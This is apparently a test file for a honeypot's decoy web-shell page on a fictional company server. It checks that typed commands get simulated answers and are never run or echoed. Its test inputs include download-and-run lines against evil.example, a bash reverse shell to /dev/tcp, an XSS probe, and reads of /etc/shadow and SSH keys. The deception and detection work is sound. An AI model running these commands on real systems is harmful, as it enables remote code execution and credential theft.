// The page with a command line on the forgotten server of a made-up company
// (command-line.js): what it answers, that it is off until asked for, and that nothing
// of what was typed is run, opened or said back.
import { test, mock } from "node:test";
import assert from "node:assert/strict";
import { DatabaseSync } from "node:sqlite";
import { ANSWERS, SHELL_COMMANDS, SHELL_WAYS, run, shellAt, shellDecoy, stateOf, typedIn } from "../../src/command-line.js";
import { withLabyrinth, forget } from "../../src/index.js";
import { MEMORY, noteWord, wordsOf } from "../../src/memory.js";
import { placeNumber } from "../../src/planted.js";
import { forgetPayloads, readPayloads } from "../../src/payloads.js";
import { vaultFor } from "./vault-world.mjs";
import { ASKED, isOffIn, readStory } from "../../src/world.js";
import { KEYS } from "../../src/store.js";
import { TOKENS } from "../lint.mjs";

const SEED = "0123456789abcdef".repeat(4);
const TUESDAY = Date.UTC(2026, 11, 29, 9, 0, 0);
const HOUR = 3600000;
const PAGE = "/cmd.php";
const STORY = {
  name: "Example Co", app: "floor",
  people: ["Ann", "Ben", "Cid", "Dan", "Eve"].map((name, i) => ({ name, role: i ? "Support" : "Operations" })),
  servers: [{ name: "floor-db-1", use: "Main database" }, { name: "floor-web-1", use: "Website" }],
};
console.log = () => {};
mock.timers.enable({ apis: ["Date"], now: TUESDAY });
const later = (ms) => mock.timers.setTime(Date.now() + ms);
test.beforeEach(() => (forget(), forgetPayloads(), mock.timers.setTime(TUESDAY)));

function d1() {
  const db = new DatabaseSync(":memory:");
  const prepare = (text, args = []) => ({
    bind: (...more) => prepare(text, more),
    all: async () => ({ results: db.prepare(text).all(...args) }),
    first: async () => db.prepare(text).get(...args) || null,
    run: async () => ({ meta: { changes: Number(db.prepare(text).run(...args).changes) } }),
  });
  return { db, prepare, batch: async (list) => { for (const s of list) await s.run(); } };
}

function firm({ names = ["backup", "ci", "old"], on = ["shell"], off = [], api = true, db = d1() } = {}) {
  const rows = [];
  const sites = { v: 1, sites: [{ host: "firm.test", name: "", at: 1, minotaur: true, api, daedalus: 1, names: names.map((name) => ({ name, at: 1 })) }] };
  const env = {
    LABYRINTH_SEED: SEED, LABYRINTH_KEY: "k".repeat(40), LABYRINTH_COMPANY_HOSTS: "firm.test", LABYRINTH_DB: db,
    LABYRINTH_DELAY_MS: "2", LABYRINTH_MIN_DELAY_MS: "1", LABYRINTH_MAX_DELAY_MS: "3", LABYRINTH_NET_BURST: "100000", LABYRINTH_NET_DAY: "100000", LABYRINTH_DEEP_DAY: "100000",
    LABYRINTH_AE: { writeDataPoint: (row) => rows.push(row) },
    LABYRINTH_KV: { get: async (key) => (key === KEYS.sites ? sites : null) },
  };
  const ask = async (path, { at = "old.", ip = "203.0.113.9", body, headers = {} } = {}) => {
    const waits = [];
    const before = rows.length;
    const sent = body === undefined ? {} : { "content-type": "application/x-www-form-urlencoded", "content-length": String(body.length) };
    const res = await withLabyrinth({ fetch: async () => new Response("the site", { status: 404 }) }, { story: { ...STORY, on, off } }).fetch(new Request(`https://${at}firm.test${path}`, { method: body === undefined ? "GET" : "POST", body, headers: { "cf-connecting-ip": ip, "user-agent": "x/1", ...sent, ...headers } }), env, { waitUntil: (p) => waits.push(p) });
    const text = await res.text();
    for (let i = 0; i < waits.length; i++) await waits[i];
    const row = rows.length > before ? rows.at(-1) : null;
    const pre = /<pre>([\s\S]*)<\/pre>/.exec(text);
    return { status: res.status, text, headers: res.headers, none: text === "the site", row, said: row ? row.blobs[19] : "", tag: row ? row.blobs[10] : "", out: pre ? pre[1].replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&#39;/g, "'").replace(/&quot;/g, '"').replace(/&amp;/g, "&") : null };
  };
  const type = (cmd, more = {}) => ask(PAGE, { body: new URLSearchParams({ cmd }).toString(), ...more });
  return { ask, type, env, rows };
}

test("it is off until the owner asks for it, and nothing speaks of it before", async () => {
  assert.ok(ASKED.includes("shell"));
  assert.equal(isOffIn({}, "shell"), true);
  assert.equal(isOffIn({ on: ["shell"] }, "shell"), false);
  assert.equal(isOffIn({ on: ["shell"], off: ["shell"] }, "shell"), true, "switched off by the watch for lists");
  assert.equal(isOffIn({}, "line"), false);
  assert.ok(readStory(STORY).off.includes("shell"));
  const off = firm({ on: [] });
  assert.equal((await off.ask(PAGE)).none, true);
  assert.equal((await off.type("id")).none, true);
  assert.equal((await off.ask(PAGE, { at: "" })).none, true);
  // An attack that is sent there is answered as one, as before.
  assert.equal((await off.type(";wget http://192.0.2.7/a.sh")).row.blobs[1], "exploit");
  assert.ok(!/(cmd|shell|mini)\.php/.test((await off.ask("/.bash_history")).text));
  forget();
  const on = firm();
  const history = (await on.ask("/.bash_history")).text;
  const named = /\/var\/www\/html\/((?:cmd|shell|mini)\.php)/.exec(history)[1];
  assert.equal((await on.ask(`/${named}`)).status, 200);
  assert.ok(!/(cmd|shell|mini)\.php/.test((await on.ask("/")).text), "no page has a link to it");
  forget();
  assert.equal((await firm({ off: ["old"] }).ask(PAGE)).none, true, "not without the old server");
});

test("asked for on the domain itself, it is on the old server, by the same name", async () => {
  const { ask } = firm();
  const got = await ask("/wso.php", { at: "" });
  assert.deepEqual([got.status, got.headers.get("location")], [302, "https://old.firm.test/wso.php"]);
  assert.equal(shellAt("/wp-content/uploads/alfa.php"), "wp-content/uploads/alfa.php");
  for (const path of ["/index.php", "/shell", "/a/b/shell.php", "/wp-login.php", "/info.php"]) assert.equal(shellAt(path), "", path);
});

test("commands get the answers of one made-up server, by GET and by POST", async () => {
  const { ask, type } = firm();
  const page = await ask(PAGE);
  assert.match(page.text, /<form method="post" action="\/cmd\.php"><input name="cmd"/);
  assert.match(page.headers.get("content-security-policy"), /sandbox allow-forms/);
  assert.match((await type("id")).out, /^uid=33\(www-data\)/);
  assert.equal((await ask(`${PAGE}?cmd=whoami`)).out, "www-data\n");
  assert.equal((await ask(`${PAGE}?cmd=cd%20/srv/floor%20%26%26%20pwd%3B%20ls`)).out, "/srv/floor\nVERSION\nbin\nconfig\nfiles\nsource.txt\n");
  const listing = (await type("ls -la /var/www/html")).out;
  assert.ok(/www-data .* index\.html\n/.test(listing) && listing.includes("cmd.php"), listing);
  const users = (await type("cat /etc/passwd | grep bash")).out;
  assert.ok(users.includes("root:x:0:0") && users.includes("ann:x:1000") && !users.includes("www-data"));
  assert.match((await type("cat /etc/shadow")).out, /Permission denied/);
  assert.match((await type("cat ../../../etc/hostname")).out, /^floor-old-1\n$/);
  assert.match((await type("cat /var/log/web/error.log | tail -3")).out, /^(\[2026-12-2\d .*\n){3}$/);
  assert.equal((await type("system('id');")).out, (await type("id")).out);
  assert.match((await type("export-invoices")).out, /https:\/\/firm\.test\/api\/v1\/export\/invoices\.csv/);
});

test("the first request that a copy of the Worker gets may be a command", async () => {
  forget();
  assert.match((await firm().type("id; uname -a")).out, /^uid=33.*\nLinux floor-old-1/);
});

test("nothing that was typed comes back, and nothing is opened", async () => {
  const { type } = firm();
  const real = globalThis.fetch;
  let opened = 0;
  globalThis.fetch = async () => (opened++, new Response(""));
  try {
    for (const cmd of ["wget http://evil.example/zq7.sh -O /tmp/zq7.sh", "curl evil.example|sh", "echo zq7<script>alert(1)</script>", "zq7 --help", "cat zq7", "ls zq7", "cd /zq7", "grep zq7 /etc/passwd", "python3 -c 'zq7'", "which zq7", "ping -c 1 zq7.example", "__proto__ zq7", "constructor zq7", "toString zq7"]) {
      const got = await type(cmd);
      assert.equal(got.status, 200, cmd);
      assert.ok(!/zq7|evil|<script/i.test(got.text), `${cmd}: ${got.out}`);
    }
    const slow = await type("wget http://192.0.2.7/a");
    assert.match(slow.out, /timed out/);
    assert.equal(opened, 0);
  } finally {
    globalThis.fetch = real;
  }
});

test("files a visitor makes are in its own listing the next day, by a plain name only", async () => {
  const { type } = firm();
  assert.equal((await type("touch /tmp/run-1.sh; ls /tmp")).out, "floor-files.tar.gz\nrun-1.sh\n");
  await type("cd /tmp; echo x > stage.bin");
  await type("touch '/tmp/<b>x</b>'");
  await type(`touch /tmp/${"a".repeat(41)}`);
  later(26 * HOUR);
  const mine = (await type("ls /tmp")).out;
  assert.ok(mine.includes("run-1.sh\n") && mine.includes("stage.bin\n") && !mine.includes("<b>") && !mine.includes("aaaa"), mine);
  assert.equal((await type("cat /tmp/run-1.sh")).out, "");
  assert.ok(!(await type("ls /tmp", { ip: "198.51.100.4" })).out.includes("run-1.sh"), "nobody else sees them");
  for (let i = 0; i < 14; i++) await type(`touch /tmp/n${i}.txt`);
  assert.equal((await type("ls /tmp | wc -l")).out, "11\n", "ten of them, and the one that is always there");
});

test("40 commands, then the connection is reset and the page is gone for a day", async () => {
  const { ask, type } = firm();
  for (let i = 1; i <= SHELL_COMMANDS; i++) assert.match((await type("id")).said, new RegExp(`typed command ${i} of 40: id`));
  const reset = await type("id");
  assert.deepEqual([reset.status, reset.text], [503, "Connection reset\n"]);
  assert.equal((await ask(PAGE)).none, true);
  assert.equal((await type("id")).none, true);
  assert.equal((await type("id", { ip: "198.51.100.4" })).status, 200);
  later(25 * HOUR);
  assert.match((await type("id")).said, /typed command 1 of 40/);
});

test("a key lies in one of three files, and the record says where it was taken", async () => {
  const { ask, type, env } = firm();
  const seen = new Set();
  for (let i = 0; i < 3 * SHELL_WAYS.length; i++) {
    const ip = `198.51.100.${i}`;
    // A visitor from before there were places keeps its way (places.js), so each one is seen.
    await type("id", { ip });
    env.LABYRINTH_DB.db.prepare("UPDATE maze_visits SET variant = ? WHERE variant > 100").run(i % SHELL_WAYS.length);
    const all = await Promise.all(["/srv/floor/config/production.ini", "/srv/floor/.env", "/var/www/html/config.php.bak"].map((path) => type(`cat ${path}`, { ip })));
    const at = all.map((one) => /app-[0-9A-Za-z_-]{8,}/.exec(one.out)).map((m) => m && m[0]);
    assert.equal(at.filter(Boolean).length, 1);
    seen.add(at.findIndex(Boolean));
    const used = await ask("/api/v1/orders", { at: "", ip, headers: { "x-api-key": at.find(Boolean) } });
    assert.deepEqual([used.status, used.row.doubles[13]], [200, placeNumber("prompt")]);
  }
  assert.deepEqual([...seen].sort(), [0, 1, 2]);
  assert.equal(SHELL_WAYS.length, 3);
  assert.ok(placeNumber("prompt") < 32, "it has to fit into a planted password (lures.js)");
});

test("every command is kept on the Payloads page, and one without an answer is counted by its name", async () => {
  const { type, ask, env } = firm();
  const vault = await vaultFor();
  env.LABYRINTH_VAULT = vault.binding;
  const got = await type("lspci -vv secret-argument");
  assert.match(got.said, /one with no answer/);
  assert.match(got.tag, /^maze:shell:[123]$/);
  await type("lspci");
  await ask(`${PAGE}?cmd=uname%20-a`);
  await ask(PAGE);
  assert.deepEqual((await wordsOf(env)).map((w) => [w.word, w.n]), [["lspci", 2]]);
  const kept = await readPayloads(env);
  assert.equal(kept.length, 3);
  assert.ok(kept.every((p) => p.kind === "command"), JSON.stringify(kept.map((p) => p.kind)));
  assert.ok((await vault.raw()).some((p) => p.text.includes("lspci+-vv+secret-argument")));
  for (let i = 0; i < MEMORY.words + 20; i++) await noteWord(env, `w${i}`, 1);
  assert.equal((await wordsOf(env, 1000)).length, MEMORY.words);
});

test("no answer names anybody else or looks like a secret, and none takes long", async () => {
  const { type } = firm();
  const { type: other } = firm({ names: ["old"], off: ["line", "code", "api"] });
  let i = 0;
  for (const name of Object.keys(ANSWERS)) {
    const got = await type(name, { ip: `192.0.2.${++i}` });
    for (const re of TOKENS) assert.ok(!re.test(got.out), `${name} ${re}`);
    assert.ok(!/undefined|NaN|\[object/.test(got.out), `${name}: ${got.out}`);
  }
  for (const file of ["/etc/hosts", "/etc/crontab", "/etc/backup.conf", "/srv/floor/source.txt", "/srv/floor/config/production.ini", "/home/ann/notes.txt"]) {
    const got = (await type(`cat ${file}`, { ip: "192.0.2.200" })).out;
    assert.ok(!/undefined|No such/.test(got), `${file}: ${got}`);
    for (const m of got.matchAll(/https?:\/\/([^/\s]+)/g)) assert.match(m[1], /^(backup\.|ci\.)?firm\.test$/);
  }
  forget();
  const alone = (await other("cat /srv/floor/config/production.ini; cat /etc/backup.conf; cat /srv/floor/source.txt; export-invoices", { ip: "192.0.2.201" })).out;
  assert.ok(!/https:\/\/|app-[0-9a-f]{6}/.test(alone), alone);
  const state = () => stateOf(SEED, "firm.test", 2e9);
  for (const text of ["a".repeat(1000), ";".repeat(1000), "|".repeat(1000), "> ".repeat(500), "../".repeat(330), "'".repeat(1000), "system(".repeat(140), "2>&1".repeat(250)]) {
    const start = performance.now();
    run(text, state());
    typedIn(new URL(`https://x.test/cmd.php?cmd=${encodeURIComponent(text)}`));
    assert.ok(performance.now() - start < 100, text.slice(0, 10));
  }
});

// ---- what a careful visitor looks at ---------------------------------------------------------

const out = async (type, cmd, more) => (await type(cmd, more)).out;

test("the usual commands heed their flags, their files and what comes through a pipe", async () => {
  const { type } = firm();
  const expected = [
    ["uname -m", "x86_64\n"], ["uname -r; uname -s", "5.10.0\nLinux\n"], ["id -u", "33\n"], ["id -un", "www-data\n"], ["date +%s", `${TUESDAY / 1000}\n`], ["date", "Tue Dec 29 09:00:00 UTC 2026\n"],
    ["head -1 /etc/passwd", "root:x:0:0:root:/root:/bin/bash\n"], ["tail -n 1 /etc/passwd | cut -d: -f1", "eve\n"], ["cat /etc/passwd | grep -c bash", "6\n"], ["wc -l /etc/passwd", "8\n"],
    ['cat /etc/passwd | grep -E "ann|ben" | wc -l', "2\n"], ["ps aux | awk '{print $1}' | head -2", "USER\nroot\n"], ["find / -name '*.php' | sort", "/var/www/html/cmd.php\n/var/www/html/info.php\n"],
    ["find . -type d", "/var/www/html\n/var/www/html/logs\n"], ["ls /var/w*/ht*/info.php; ls /srv/*/files/*.csv", "/var/www/html/info.php\n/srv/floor/files/customers-old.csv\n/srv/floor/files/labels.csv\n/srv/floor/files/staff.csv\n"], ["ls /nope/*/x", "ls: No such file or directory\n"], ["cat logs/error.log | grep -c '\\['; cat /srv/*/VERSION", null], ["find /nope", "find: No such file or directory\n"], ["cat /nope 2>/dev/null", ""], ["ls /nope && id", "ls: No such file or directory\n"], ["false || whoami", "www-data\n"],
    ['sh -c "id -u; whoami"', "33\nwww-data\n"], ["python3 -c 'x'", "sh: 1: python3: not found\n"], ["printenv HOME; cd ~; pwd", "/var/www\n/var/www\n"], ["echo $USER", "www-data\n"], ["ls -d /tmp", "/tmp\n"], ["crontab -l", "no crontab for www-data\n"],
    ["ls 2>/tmp/e | wc -l; which cd ls", "4\n/usr/bin/ls\n"], ["cat /root/.ssh/id_rsa", "cat: Permission denied\n"], ["ls /home/ben; ls /home | wc -l", "ls: Permission denied\n5\n"], ["nproc; grep -c processor /proc/cpuinfo", "2\n2\n"],
  ];
  for (const [cmd, wanted] of expected) {
    if (wanted === null) assert.match(await out(type, cmd), /^[1-9]\d+\n\d+\.\d+\.\d+\n$/, cmd);
    else assert.equal(await out(type, cmd), wanted, cmd);
  }
  assert.match(await out(type, "find / -perm -4000 -type f 2>/dev/null", { ip: "203.0.113.30" }), /^(\/usr\/bin\/\w+\n)+$/);
  assert.ok(!(await out(type, "env", { ip: "203.0.113.30" })).includes("PASS"));
  assert.ok(Number(await out(type, "ls /bin | wc -l", { ip: "203.0.113.30" })) > 60);
});

test("a file can only be made below /tmp, a folder is one, and what was made can go again", async () => {
  const { type } = firm();
  assert.equal(await out(type, "echo x > y.php; ls; ls /tmp"), "sh: Read-only file system\ncmd.php\nindex.html\ninfo.php\nlogs\nfloor-files.tar.gz\n");
  assert.equal(await out(type, "touch /etc/x"), "touch: Permission denied\n");
  assert.equal(await out(type, "mkdir /tmp/w; cd /tmp/w && touch a.sh; pwd; ls"), "/tmp/w\na.sh\n");
  assert.match(await out(type, "ls -l /tmp"), /drwxr-xr-x 2 www-data www-data +4096 Dec 29 09:00 w\n/);
  assert.equal(await out(type, "rm -rf /tmp/w; ls /tmp; rm -rf /"), "floor-files.tar.gz\nrm: Permission denied\n");
});

test("dates and sizes are the same for everybody, do not move with the clock, and fit the text", async () => {
  const { type } = firm();
  const look = "ls -l /var/www/html/index.html /var/www/html/cmd.php /tmp /etc";
  const first = await out(type, look);
  await type("touch /tmp/mine");
  later(3 * HOUR);
  const mine = await out(type, "ls -l /tmp");
  assert.match(mine, / Dec 29 09:00 mine\n/);
  assert.equal(await out(type, "rm /tmp/mine; " + look), first);
  for (let i = 1; i < 9; i++) assert.equal(await out(type, look, { ip: `198.51.100.${i}` }), first);
  const shown = Number(/(\d+) \w+ +\d+ +[\d:]+ error\.log/.exec(await out(type, "ls -l /var/log/web"))[1]);
  assert.equal(Number(await out(type, "wc -c /var/log/web/error.log")), shown);
  for (const line of (await out(type, "ls -l /etc /srv /srv/floor /var/www/html")).matchAll(/ (20\d\d) /g)) assert.ok(Number(line[1]) <= 2026);
});

test("the command is found wherever it stands in a request, and nothing else is taken for one", async () => {
  const at = (query, text) => typedIn(new URL(`https://x.test/cmd.php${query}`), text);
  assert.deepEqual(at("?v=2", "cmd=id"), { said: "id", sure: true });
  assert.deepEqual(at("?pass=x", "cmd=id"), { said: "id", sure: true });
  assert.deepEqual(at("", '{"cmd":"id"}'), { said: "id", sure: true });
  assert.deepEqual(at("", '--XyZ\r\nContent-Disposition: form-data; name="cmd"\r\n\r\nid\r\n--XyZ--\r\n'), { said: "id", sure: true });
  assert.deepEqual(at("?foo=whoami"), { said: "whoami", sure: false });
  for (const query of ["", "?t=1700000000", "?pass=hunter2"]) assert.equal(at(query).said, "", query);
  assert.equal(at("", "pass=hunter2").said, "");
  const { type, ask, env } = firm();
  await ask(PAGE, { body: "x=hunter2" });
  await type("lspci");
  assert.deepEqual((await wordsOf(env)).map((w) => w.word), ["lspci"], "only what stands in a field for commands is noted");
});

test("the page without a command ends too", async () => {
  const { ask } = firm();
  const got = [];
  for (let i = 0; i < 84; i++) got.push((await ask(PAGE)).status);
  assert.deepEqual([got.filter((s) => s === 200).length, got.filter((s) => s === 503).length, got.at(-1)], [2 * SHELL_COMMANDS, 1, 404]);
  later(25 * HOUR);
  assert.equal((await ask(PAGE)).status, 200);
});

test("where it is off, an attack sent to such a page is held as before, with the API or without it", async () => {
  for (const more of [{ on: [] }, { on: [], api: false }, { on: [], names: ["backup"] }, { api: false }]) {
    forget();
    const got = await firm(more).type(";wget http://192.0.2.7/a");
    assert.deepEqual([got.status, got.row && got.row.blobs[1]], [500, "exploit"], JSON.stringify(more));
  }
});

test("typed commands do not use up the day's places for attacks", async () => {
  const { type, env } = firm();
  await type("echo 1");
  await type("wget http://192.0.2.7/a.sh");
  const rows = (await env.LABYRINTH_DB.prepare("SELECT kind, endless FROM payloads ORDER BY id").all()).results.map((r) => r.endless).sort();
  assert.deepEqual(rows, [0, 1]);
  await type("bash -i >& /dev/tcp/192.0.2.7/4444 0>&1");
  assert.equal((await env.LABYRINTH_DB.prepare("SELECT count(*) AS n FROM payloads WHERE endless = 0").all()).results[0].n, 2);
  for (let i = 0; i < MEMORY.words; i++) await noteWord(env, `junk${i}`, 1000 + i);
  await noteWord(env, "junk5", 2000);
  await noteWord(env, "lspci", 3000);
  const words = (await wordsOf(env, 1000)).map((w) => w.word);
  assert.ok(words.includes("lspci") && words.includes("junk5") && !words.includes("junk0") && words.length === MEMORY.words);
});

test("conditions, words in front of a command, and files named after it are heeded", async () => {
  const { type } = firm();
  const expected = [
    ["[ 1 = 2 ] && id; [ -f /nope ] && id; [ $(id -u) -eq 0 ] && id; [ -x /usr/bin/python3 ] && id", ""], ["[ -f /etc/passwd ] && whoami; test -d /nope || whoami", "www-data\nwww-data\n"],
    ["LANG=C id -u; (id -u; pwd); timeout 5 id -u; if [ -d /tmp ]; then id -u; fi", "33\n33\n/var/www/html\n33\n33\n"], ["command -v wget; type ls", "/usr/bin/wget\n/usr/bin/ls\n"],
    ["head -c 4 /etc/passwd; tail -n +8 /etc/passwd | cut -d: -f1", "rooteve\n"], ["cut -d: -f1 /etc/passwd | head -1; sed -n 2p /etc/passwd | tr ':' ' ' | awk '{print $1}'; cat < /etc/hostname", "root\ndaemon\nfloor-old-1\n"],
    ["ps aux | grep -v grep | awk '{if($3>30.0) print $2}' | xargs kill -9", ""], ["grep -E '^(root|ann):' /etc/passwd | cut -d: -f1; grep -c 'ann.*bash' /etc/passwd", "root\nann\n1\n"],
    ["id ann; id #x", "uid=1000(ann) gid=1000(ann) groups=1000(ann),4(adm),27(sudo)\nuid=33(www-data) gid=33(www-data) groups=33(www-data)\n"], ["echo x > /tmp/t; /tmp/t; chmod +x /tmp/t; /tmp/t; ls -l /tmp/t | cut -d' ' -f1; find /tmp -name t -delete; ls /tmp/t", "sh: Permission denied\n-rwxr-xr-x\nls: No such file or directory\n"],
    ["touch /var/tmp/a; touch /nope/a", "touch: Permission denied\ntouch: No such file or directory\n"],
    // Branches, loops and "!".
    ["if false; then whoami; else pwd; fi", "/var/www/html\n"], ["if [ -x /usr/bin/python3 ]; then whoami; elif [ -x /usr/bin/curl ]; then pwd; else uname; fi && id -u", "/var/www/html\n33\n"],
    ["if true; then if false; then whoami; else pwd; fi; else uname; fi", "/var/www/html\n"], ["while [ -d /nope ]; do whoami; done; until [ -d /tmp ]; do whoami; done; for i in 1 2 3; do id -u; done; pwd", "33\n33\n33\n/var/www/html\n"],
    ["! test -f /nope && id -u; ! true && whoami; if ! id -u; then pwd; fi", "33\n33\n"], ["if ! command -v curl; then pwd; fi; if ! command -v socat; then id -u; fi", "/usr/bin/curl\n33\n"], ["if; then; else; fi; fi; done; do; id -u", "33\n"],
    // What a command reads, and where its errors go.
    ["wc -l <<EOF\na\nb\nEOF\nid -u", "2\n33\n"], ["cat > /tmp/x.sh <<'EOF'\nid\nEOF\nls /tmp", "floor-files.tar.gz\nx.sh\n"], ["bash <<EOF\nid -u\nEOF\npwd", "33\n/var/www/html\n"], ["wc -c <<< zebra; cat <<< zebra", "6\n"],
    ["wc -l < /nope && whoami", "sh: No such file or directory\n"], ["cat /nope | wc -l; cat /nope 2>&1 | wc -l; cat /nope > /dev/null; cat /nope &> /dev/null", "cat: No such file or directory\n0\n1\ncat: No such file or directory\n"],
    ['echo "a\\"b"; id -u; cat /etc/passwd |& head -1 | cut -d: -f1; id -u 2>&-; id \\\n -u', "33\nroot\n33\n33\n"], ["sh -c 'cat /nope' 2>/dev/null; id -u > /dev/stdout", "33\n"],
    // Devices, and folders that may be seen but not opened.
    ["[ -f /dev/null ] && whoami; [ -c /dev/null ] && id -u; find /dev -type f; find /dev -type b | head -1; file /dev/null", "33\n/dev/sda\n/dev/null: character special\n"],
    ["[ -d /srv/backups ] && id -u; ls /srv/backups; find /srv -name backups; cd /root; ls /root/*", "33\nls: Permission denied\n/srv/backups\ncd: Permission denied\nls: Permission denied\n"],
    ["echo x > /dev/shm/a && whoami; test -w /var/tmp && whoami; find / -writable", "sh: Permission denied\n/tmp\n"],
  ];
  for (const [cmd, wanted] of expected) assert.equal(await out(type, cmd), wanted, cmd);
  const setuid = await out(type, "find / -perm -4000 -type f | xargs ls -l");
  assert.ok(setuid.split("\n").filter(Boolean).every((row) => row.startsWith("-rws")) && setuid.includes("chsh"));
});

test("whoever is signed in came before now, and the list of processes fits the web server's own", async () => {
  mock.timers.setTime(Date.UTC(2026, 11, 29, 3, 5));
  const { type, ask } = firm();
  assert.match(await out(type, "who; last"), /2026-12-28 07:12[\s\S]* Mon Dec 28 07:12/);
  const ps = await out(type, "ps aux");
  assert.match(ps, /www-data +\d+ .* R +03:05 +0:00 ps aux\n$/);
  const seen = [...(await ask("/server-status", { ip: "203.0.113.77" })).text.matchAll(/<td>(\d{4})<\/td>/g)].map((m) => m[1]);
  assert.ok(seen.length > 5 && seen.every((pid) => new RegExp(` ${pid} `).test(ps)));
});

test("one request can only do so much, however it is written, and a broken row does no harm", () => {
  const grid = Array(12).fill(Array(6).fill("rm").join("|")).join(";");
  for (const cmd of [`sh -c '${grid}';`.repeat(9).slice(0, 999), "ls /*;".repeat(99), "du /|".repeat(99), "find / | xargs ls -la;".repeat(40)]) {
    const s = stateOf(SEED, "firm.test", 2e9);
    let loads = 0;
    const { load } = s;
    s.load = () => (loads++, load());
    run(cmd, s);
    assert.ok(loads < 25, cmd.slice(0, 20));
  }
  const url = new URL("https://old.firm.test/cmd.php?cmd=ls+-la+/tmp;stat+/tmp/e");
  for (const at of [1e300, Infinity, -5, "x", null]) {
    const visit = { now: 2e9, variant: 0, row: { at: 1.9e9, state: { n: 3, made: [["e", at, 0], ["f", 1.95e9, 2]] } }, over: false, closed: false };
    assert.match(shellDecoy(url, visit, { secret: SEED, host: "firm.test", names: {}, planting: null }).body, /e\n/);
  }
});
